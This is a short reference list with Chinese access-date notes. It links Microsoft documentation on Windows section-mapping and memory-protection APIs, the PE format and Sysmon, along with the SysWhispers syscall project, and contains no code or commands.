- [NtMapViewOfSection function (wdm)](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-ntmapviewofsection) （访问于 2026-12-13）
- [NtCreateSection function (wdm)](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-ntcreatesection) （访问于 2026-12-13）
- [VirtualProtect function](https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotect) （访问于 2026-12-13）
- [PE Format](https://learn.microsoft.com/en-us/windows/win32/debug/pe-format) （访问于 2026-12-13）
- [SysWhispers](https://github.com/jthuraisamy/SysWhispers) （访问于 2026-12-13）
- [Sysmon](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon) （访问于 2026-12-13）
